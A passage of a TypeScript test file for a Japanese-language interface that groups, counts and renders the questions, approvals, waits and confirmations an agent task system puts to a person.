  ]);
  expect(waitChoices(waitAsk("d1", "depends", { choices: ["待ち続ける", "止める"] }))).toEqual({ stop: "止める", keep: "待ち続ける" });
  // a retrying stop's wait has 止める only: it is still in a heading, with no 待ち続ける to send
  const only = waitAsk("r1", "stop", { choices: ["止める"] });
  expect(waitChoices(only)).toEqual({ stop: "止める", keep: null });
  expect(answerButtons(only).map((b) => b.answer)).toEqual([{ kind: "choice", choice: "止める" }]);
  expect(waitGroups([only, w]).map((g) => [g.kind, g.asks.map((x) => x.id)])).toEqual([["depends", ["waitover:d1"]], ["stop", ["waitover:r1"]]]);
  // choices that are not the two are not guessed at by position
  expect(waitChoices(waitAsk("d1", "depends", { choices: ["A: 進める", "B: やめる"] }))).toBeNull();
  expect(answerButtons(waitAsk("c1", "command", { answers: [], choices: [] }))).toEqual([]);
  expect(answerButtons(waitAsk("d3", "depends", { answers: [] }))).toEqual([]);
  // the card's reason is the row's title today too: the heading does not change it
  expect(askRows([w])[0]!.lead).toBe("待ちが上限を過ぎた: PR #5 を 4 日（上限 3 日） 待っている");
  // two waits of one Task are two cards under their headings, and its other question is still one row
  const ws = { id: "w", name: "alpha" };
  const t1 = { id: "t1", title: "Task 1" };
  expect(workspaceChips([waitAsk("d1", "depends", { workspace: ws, task: t1 }), waitAsk("j1", "job", { workspace: ws, task: t1 }), ask({ id: "q", kind: "check", workspace: ws, task: t1, question: "q" })])).toEqual([{ key: "w", name: "alpha", count: 3 }]);
});

test("cardState: a wait answered from its card (keep or stop) shows answered, not 未回答; an unanswered card keeps its own state", () => {
  const wait = ask({ kind: "wait", state: "open" });
  expect(cardState(wait, "keep")).toBe("answered");
  expect(cardState(wait, "stop")).toBe("answered");
  expect(cardState(wait, undefined)).toBe("open");
  expect(cardState(ask({ kind: "wait", state: "held" }), undefined)).toBe("held");
});

describe("needsItems: the lines the person has to answer", () => {
  const ws = { id: "w1", name: "alpha" };
  const waitAsk = (id: string, task: string) => ask({ id, kind: "wait", workspace: ws, task: { id: task, title: task }, wait: { kind: "depends" } as Ask["wait"], answers: ["choice"], choices: ["待ち続ける", "止める"] });

  test("a PBI's decision and stop are one line; a Task's check and its reply-waiting line are one line; another Task is another line", () => {
    const items = needsItems([
      ask({ id: "d", kind: "decision", workspace: ws, pbi: { number: 5, title: "p", url: "u" } }),
      ask({ id: "check:tk:1", kind: "check", workspace: ws, task: { id: "tk", title: "t" } }),
      ask({ id: "s", kind: "stop", workspace: ws, pbi: { number: 5, title: "p", url: "u" } }),
      ask({ id: "reply:tk@2", kind: "check", workspace: ws, task: { id: "tk", title: "t" } }),
      ask({ id: "reply:tk2@2", kind: "check", workspace: ws, task: { id: "tk2", title: "u" } }),
    ]);
    expect(items.map((i) => [i.kind, i.asks.map((a) => a.id)])).toEqual([["row", ["d", "s"]], ["row", ["check:tk:1", "reply:tk@2"]], ["row", ["reply:tk2@2"]]]);
  });

  test("tool approvals are a line each, and so is a wait past its limit that is answered here", () => {
    const items = needsItems([ask({ id: "ap1", kind: "approval", task: { id: "tk", title: "t" } }), ask({ id: "ap2", kind: "approval", task: { id: "tk", title: "t" } }), waitAsk("w1", "x"), waitAsk("w2", "x")]);
    expect(items.map((i) => [i.kind, i.asks.map((a) => a.id)])).toEqual([["approval", ["ap1"]], ["approval", ["ap2"]], ["wait", ["w1"]], ["wait", ["w2"]]]);
  });

  test("an automatic one, a deferred one and an answered one are not lines; the items keep the order given", () => {
    const items = needsItems([
      ask({ id: "z", kind: "decision", workspace: ws, pbi: { number: 9, title: "p", url: "u" } }),
      ask({ id: "auto", kind: "stop", needs: "auto", workspace: ws, pbi: { number: 1, title: "p", url: "u" } }),
      ask({ id: "later", kind: "confirmation", state: "held", deferred: "later", workspace: ws, pbi: { number: 2, title: "p", url: "u" } }),
      ask({ id: "due", kind: "confirmation", deferred: "due", workspace: ws, pbi: { number: 3, title: "p", url: "u" } }),
      ask({ id: "done", kind: "check", state: "answered", workspace: ws, task: { id: "d", title: "d" } }),
      ask({ id: "a", kind: "decision", state: "held", workspace: ws, pbi: { number: 4, title: "p", url: "u" } }),
    ]);
    expect(items.map((i) => i.key)).toEqual(["w1:pbi:9", "w1:pbi:4"]);
  });

  test("needsCount is what the Workspace buttons add up to, and a live approval the list does not have is counted besides", () => {
    const asks = [ask({ id: "ap", kind: "approval", workspace: ws }), ask({ id: "d", workspace: ws, pbi: { number: 5, title: "p", url: "u" } }), ask({ id: "n" }), waitAsk("w", "x")];
    expect(needsCount(asks)).toBe(4);
    expect(workspaceChips(asks).reduce((n, c) => n + c.count, 0)).toBe(needsCount(asks));
    const live = [{ taskId: "tk", id: "p1" }, { taskId: "x", id: "ap" }] as never;
    expect(unlistedApprovals([ask({ id: "approval:tk:p1" })], live).map((a) => a.id)).toEqual(["ap"]);
  });

  test("needsTotal: the list's rows plus the live approvals it lacks; the fallback when the list could not be read", () => {
    const asks = [ask({ id: "approval:tk:p1", kind: "approval", workspace: ws }), ask({ id: "d", workspace: ws, pbi: { number: 5, title: "p", url: "u" } })];
    const live = [{ taskId: "tk", id: "p1" }, { taskId: "x", id: "ap" }] as never;
    expect(needsTotal(asks, [], 9)).toBe(2);
    expect(needsTotal(asks, live, 9)).toBe(3);
    expect(needsTotal(null, live, 9)).toBe(9);
  });

  test("alwaysShown: a tool approval, a stop's grant and a choice with a grant are never folded; a plain decision is", () => {
    const one = (a: Ask) => needsItems([a])[0]!;
    expect(alwaysShown(one(ask({ id: "ap", kind: "approval" })))).toBe(true);
    expect(alwaysShown(one(ask({ id: "g", kind: "stop", grant: "git push だけ許可します", answers: ["grant"] })))).toBe(true);
    expect(alwaysShown(one(ask({ id: "c", kind: "check", choices: ["A", "B — 許可: x"], grants: [null, "x"], answers: ["choice"] })))).toBe(true);
    expect(alwaysShown(one(ask({ id: "d", kind: "decision", choices: ["A"], answers: ["choice"] })))).toBe(false);
    // a question tool's option says its grant in its description
    const q = (description: string) => [{ question: "どれ", header: "h", multiSelect: false, options: [{ label: "A", description: "止める" }, { label: "B", description }] }] as Ask["questions"];
    expect(alwaysShown(one(ask({ id: "q", kind: "check", questions: q("進める — 許可: git push だけ許可します"), answers: ["questions"] })))).toBe(true);
    expect(alwaysShown(one(ask({ id: "q2", kind: "check", questions: q("進める"), answers: ["questions"] })))).toBe(false);
  });

  test("asksReadKey moves when a Task is judged or marked 確認済み, and not on an event that only moves updatedAt", () => {
    const tk = { id: "a", statusAt: 1, outcome: "unknown", reviewedAt: null, updatedAt: 1 };
    expect(asksReadKey([tk])).toBe(asksReadKey([{ ...tk, updatedAt: 2 }] as never));
    expect(asksReadKey([tk])).not.toBe(asksReadKey([{ ...tk, outcome: "needs_action" }]));
    expect(asksReadKey([tk])).not.toBe(asksReadKey([{ ...tk, reviewedAt: 5 }]));
    expect(asksReadKey([tk])).not.toBe(asksReadKey([{ ...tk, statusAt: 2 }]));
  });

  test("asksReadKey: a Task that starts running adds no read; one that stops or resumes moves it", () => {
    const stopped = { id: "a", status: "idle", statusAt: 1, outcome: "needs_action", reviewedAt: null };
    const started = { id: "b", status: "running", statusAt: 3, outcome: null, reviewedAt: null };
    expect(asksReadKey([stopped, started])).toBe(asksReadKey([stopped]));
    expect(asksReadKey([stopped, { ...started, status: "idle", statusAt: 4 }])).not.toBe(asksReadKey([stopped]));
    expect(asksReadKey([{ ...stopped, status: "running", statusAt: 5 }])).not.toBe(asksReadKey([stopped]));
  });

  test("asksReadOnView: the approvals screen's arrival and leaving and the return to Home read; opening a Task from Home and the first screen do not", () => {
    expect(asksReadOnView("home", "task")).toBe(false);
    expect(asksReadOnView("", "home")).toBe(false);
    expect(asksReadOnView("home", "home")).toBe(false);
    expect(asksReadOnView("task", "home")).toBe(true);
    expect(asksReadOnView("home", "approvals")).toBe(true);
    expect(asksReadOnView("approvals", "task")).toBe(true);
  });

  test("notResumed: an answer taken while the Task did not go on says why; one that went on, or resumes nothing, says nothing", () => {
    expect(notResumed({ ask: ask({ resume: { state: "failed", reason: "予算を超えています", taskId: "tk" } as Ask["resume"] }) })).toContain("予算を超えています");
    expect(notResumed({ ask: ask({ resume: { state: "running", reason: null, taskId: "tk" } as Ask["resume"] }) })).toBeNull();
    expect(notResumed({ ask: ask({}) })).toBeNull();
    expect(notResumed({ ask: null })).toBeNull();
  });

  test("waitsToResume: an answer taken while the work waits to resume says so, with the reason when there is one; nothing for another state", () => {
    const of = (resume: unknown) => waitsToResume({ ask: ask({ state: "answered", resume: resume as Ask["resume"] }) });
    expect(of({ state: "queued", reason: "ci: failure", taskId: null })).toBe("答えは受け付けました。再開待ち: ci: failure");
    expect(of({ state: "queued", reason: null, taskId: null })).toBe("答えは受け付けました。再開待ち");
    expect(of({ state: "running", reason: null, taskId: "tk" })).toBeNull();
    expect(of({ state: "failed", reason: "budget exceeded", taskId: "tk" })).toBeNull();
    expect(of(undefined)).toBeNull();
    expect(waitsToResume({ ask: null })).toBeNull();
  });
});

test("a reply-waiting line is answered in words from the Task's own box, so the Task's screen does not list it twice", () => {
  const t = { id: "tk", title: "t" };
  const reply = ask({ id: "reply:tk@2", kind: "check", task: t, question: "返事待ち", answers: ["text"] });
  expect(isReplyAsk(reply)).toBe(true);
  expect(taskAsks([reply, ask({ id: "check:tk:1", kind: "check", task: t })], "tk").map((a) => a.id)).toEqual(["check:tk:1"]);
  // a check with no question and no choice that takes words is a reply; a question tool's check, and one with a choice, is not
  expect(takesReply(reply)).toBe(true);
  expect(takesReply(ask({ kind: "check", answers: ["text"], choices: ["A"] }))).toBe(false);
  expect(takesReply(ask({ kind: "stop", answers: ["text"] }))).toBe(true);
  expect(takesReply(ask({ kind: "decision", answers: ["text"] }))).toBe(false);
});

test("words reach the Task from a stop and from a check with no Issue, choices beside them or not; the answer carries the card's heads and the ones drawn over the box", async () => {
  const t = { id: "tk", title: "t" };
  const issue = { number: 1, url: "u" };
  expect([ask({ kind: "stop", answers: ["text"], task: t, issue }), ask({ kind: "check", answers: ["text"], task: t }), ask({ kind: "check", answers: ["text"], task: t, issue }), ask({ kind: "stop", answers: ["text"] }), ask({ kind: "check", answers: ["choice", "text"], choices: ["A"], task: t }), ask({ kind: "stop", answers: ["grant"], task: t })].map(repliesToTask)).toEqual([true, true, false, false, true, false]);
  const card = { repo: "o/a", pr: 1, head: "a".repeat(40) };
  const box = { repo: "o/a", pr: 2, head: "b".repeat(40) };
  const bodies: unknown[] = [];
  const real = globalThis.fetch;
  globalThis.fetch = (async (_url: unknown, init?: RequestInit) => {
    bodies.push(JSON.parse(String(init?.body)));
    return new Response("{}", { headers: { "content-type": "application/json" } });
  }) as typeof fetch;
  try {
    await asksApi.answerAsk({ id: "x", grantHeads: [card] }, { kind: "text", text: "進めてよい" }, undefined, [box]);
    await asksApi.answerAsk({ id: "x", grantHeads: [card] }, { kind: "hold" });
  } finally {
    globalThis.fetch = real;
  }
  expect(bodies.map((b) => (b as { seenHeads: unknown }).seenHeads)).toEqual([[card, box], [card]]);
});

test("AnswerArea compact: no 「次回も使う」 form and the choice's impact line and the grant line stay", () => {
  const policy = { scopes: ["once" as const, "repo" as const], note: null, defaults: { target: "PR #12", when: [], expiresAt: NOW + 86_400_000 }, applied: null, previous: null };
  const B = "B: 登録する — 影響: 毎日 PR が出る — 許可: 定期実行 sch_x を登録することだけ許可します";
  const x = ask({ id: "c", kind: "check", answers: ["choice"], choices: ["A: 登録しない", B], task: { id: "tk", title: "t" }, policy: policy as Ask["policy"] });
  const full = renderToStaticMarkup(createElement(AnswerArea, { ask: x, busy: false, onAnswer: () => undefined }));
  expect(full).toContain("次回も使う");
  expect(full).toContain("影響: 毎日 PR が出る");
  const compact = renderToStaticMarkup(createElement(AnswerArea, { ask: x, busy: false, compact: true, onAnswer: () => undefined }));
  expect(compact).not.toContain("次回も使う");
  expect(compact).toContain("影響: 毎日 PR が出る");
  expect(compact).toContain("許可: 定期実行 sch_x を登録することだけ許可します");
  expect(compact).toContain("B: 登録する");
});

test("a question that cannot be answered now (deferred) is in the 待機中 group (apart from the ones that go on by themselves) and is not counted; its reason is one line", () => {
  const later = ask({ id: "l", kind: "confirmation", state: "held", deferred: "later", answers: ["confirm", "hold"] });
  const blocked = ask({ id: "b", kind: "stop", deferred: "blocked", blockers: [{ kind: "depends", detail: "PR #5 のマージ" }] as Ask["blockers"] });
  const due = ask({ id: "d", kind: "confirmation", deferred: "due", conditions: [{ key: "after", value: "2026-12-10", met: false }] });
  const open = ask({ id: "o", kind: "confirmation", answers: ["confirm", "hold"] });
  const all = [later, blocked, due, open];
  expect(groupAsks(all).map((g) => [g.key, g.asks.map((a) => a.id)])).toEqual([["person", ["o"]], ["waiting", ["l", "b", "d"]]]);
  expect(needsCount(all)).toBe(1);
  // beside a stop that goes on by itself: 待機中 and 実行中 are two groups, in that order
  const auto = ask({ id: "u", kind: "stop", needs: "auto" });
  expect(groupAsks([auto, ...all]).map((g) => [g.key, g.label, g.asks.map((a) => a.id)])).toEqual([["person", "あなたの判断待ち", ["o"]], ["waiting", "待機中", ["l", "b", "d"]], ["auto", "実行中", ["u"]]]);
  expect(deferredRows(all).flatMap((r) => r.asks.map((a) => a.id)).sort()).toEqual(["b", "d", "l"]);
  expect(deferredLine(later)).toBe("あとでにした利用者確認");
  expect(deferredLine(blocked)).toBe("回答だけでは解除されません: PR #5 のマージ");
  expect(deferredLine(due)).toBe("期日 2026-12-10 まで");
  // the rail's second line: a deferred question says why it waits, a wait that goes on by itself says the head of its reason
  expect(deferredRowLine(blocked)).toBe(deferredLine(blocked));
  expect(deferredRowLine(ask({ id: "w", kind: "wait", needs: "auto", reason: "PR のレビューを待つ" }))).toBe("PR のレビューを待つ");
});

test("answerButtons: a confirmation's hold is あとで, a later one's is 要対応に戻す; a decision's stays 保留; an approval or a stop has none", () => {
  const confirm = ask({ kind: "confirmation", answers: ["confirm", "hold"] });
  expect(answerButtons(confirm).map((b) => [b.label, b.answer])).toEqual([["確認した", { kind: "confirm", ok: true }], ["あとで", { kind: "hold" }]]);
  expect(answerButtons({ ...confirm, state: "held", deferred: "later" }).map((b) => [b.label, b.answer]).at(-1)).toEqual(["要対応に戻す", { kind: "hold", release: true }]);
  expect(answerButtons(ask({ kind: "decision", answers: ["text", "hold"] })).map((b) => b.label)).toEqual(["保留"]);
  const none = [ask({ kind: "approval", answers: ["allow", "deny"] }), ask({ kind: "stop", answers: ["text"] })].flatMap(answerButtons);
  expect(none.map((b) => b.label)).not.toContain("あとで");
});

test("a wait whose conditions all met is a row of its own with 続ける and 片づける sending the question's choices; it is under no wait heading", () => {
  const met = ask({ id: "waitmet:t1:k|x@9", kind: "wait", task: { id: "t1", title: "Task t1" }, reason: "条件が済んだ: Issue #5 が 2026-11-20 03:00 UTC に済んだが再開していない", choices: ["続ける", "片づける"], answers: ["choice"], route: "task", source: { label: "停止記録", url: null, taskId: "t1" } });
  expect(answerButtons(met).map((b) => [b.label, b.answer])).toEqual([["続ける", { kind: "choice", choice: "続ける" }], ["片づける", { kind: "choice", choice: "片づける" }]]);
  expect(waitChoices(met)).toBeNull();
  expect(waitGroups([met])).toEqual([]);
  expect(needsItems([met]).map((i) => [i.kind, i.asks.map((a) => a.id)])).toEqual([["row", ["waitmet:t1:k|x@9"]]]);
});

describe("readsTaskAsks", () => {
  // as the stored records give them: an open approval leaves the outcome unknown, a held wait keeps waits with no deciding stop
  const cases = [
    { name: "stopped 要対応", task: { status: "done", outcome: "needs_action" }, conv: true },
    { name: "an open approval", task: { status: "waiting", outcome: "unknown" }, conv: false },
    { name: "a wait past its limit", task: { status: "done", outcome: "waits" }, conv: false },
  ] as const;
  for (const c of cases) {
    test(`「いま」 reads the questions for ${c.name}; the conversation ${c.conv ? "does too" : "does not"}`, () => {
      expect(readsTaskAsks(c.task as never, [], true)).toBe(true);
      expect(readsTaskAsks(c.task as never, [], false)).toBe(c.conv);
    });
  }
  test("a stop a person decides is read on the conversation too", () => {
    expect(readsTaskAsks({ status: "done", outcome: "waits" } as never, [{ next: "decide" }] as never, false)).toBe(true);
  });
});

describe("fixWaitRows: the confirmations answered 違う that wait to be fixed", () => {
  const rejected = ask({ id: "confirm:ws#7208:6", kind: "confirmation", state: "answered", pbi: { number: 7208, title: "実機", url: "u" }, answers: [], rejected: { reason: "再登録が要る", at: 5 }, resume: { state: "running", reason: null, taskId: "tk_fix", at: 6 } });
  const open = ask({ id: "confirm:ws#7300:2", kind: "confirmation", pbi: { number: 7300, title: "別", url: "u" }, answers: ["confirm", "hold"] });
  test("only an answered confirmation with a rejection is in it; it is not an open question, and has no answer button", () => {
    expect(fixWaitRows([open, rejected, ask({ id: "plain", kind: "confirmation", state: "answered" })]).flatMap((r) => r.asks.map((a) => a.id))).toEqual(["confirm:ws#7208:6"]);
    expect(needsItems([rejected]).length).toBe(0);
    expect(answerButtons(rejected)).toEqual([]);
  });
  test("the line says the fixing Task runs, or why it waits", () => {
    expect(fixWaitLine(rejected)).toBe("直す Task が動いています");
    expect(fixWaitLine({ ...rejected, resume: { state: "queued", reason: "ほかの Task が動いている", taskId: null, at: 6 } })).toContain("ほかの Task が動いている");
    // no resume recorded yet: no line (not 「回答済み」)
    expect(fixWaitLine({ ...rejected, resume: null })).toBeNull();
  });
});

test("askCardParts: a question from a last reply has its source as `from`, and 元の記録 is not among the facts again", () => {
  const gate = askCardParts(ask({ question: "マージしてよいか", source: { label: "マージ判定の記録", url: null, taskId: "tk" } }));
  expect(gate.from).toBe("出所: マージ判定の記録");
  expect(gate.facts.map((f) => f.label)).not.toContain("元の記録");
  const plain = askCardParts(ask({ question: "どちらか", source: { label: "Task の会話", url: null, taskId: "tk" } }));
  expect(plain.from).toBeNull();
  expect(plain.facts.map((f) => f.label)).toContain("元の記録");
});

test("a permission on a card shows the PR and the first 9 digits of its head, once, beside its sentence; a head not read is said", () => {
  const SENTENCE = "PR #41 をマージしてよい";
  const grantHeads = [{ repo: "acme/app", pr: 41, head: "1234567890".repeat(4) }, { repo: "acme/app", pr: 4, head: null }];
  const html = (over: Partial<Ask>) => renderToStaticMarkup(createElement(AnswerArea, { ask: ask({ grantHeads, ...over }), busy: false, onAnswer: () => undefined }));
  const card = html({ kind: "stop", answers: ["grant", "text"], grant: SENTENCE });
  const line41 = "対象: acme/app の PR #41（head 123456789）";
  const line4 = "対象: acme/app の PR #4（head は未取得）";
  expect(card.split(line41)).toHaveLength(2);
  expect(card.split(line4)).toHaveLength(2);
  expect(card.indexOf(line41)).toBeGreaterThan(card.indexOf(`許可: ${SENTENCE}`));
  // a question tool's options carry the sentence: no button of the card's shows it, the line is there all the same
  const q = { header: null, question: "進めるか", options: [{ label: "A", description: `する — 許可: ${SENTENCE}` }], multiSelect: false };
  expect(html({ kind: "check", answers: ["questions"], questions: [q] })).toContain(line41);
});
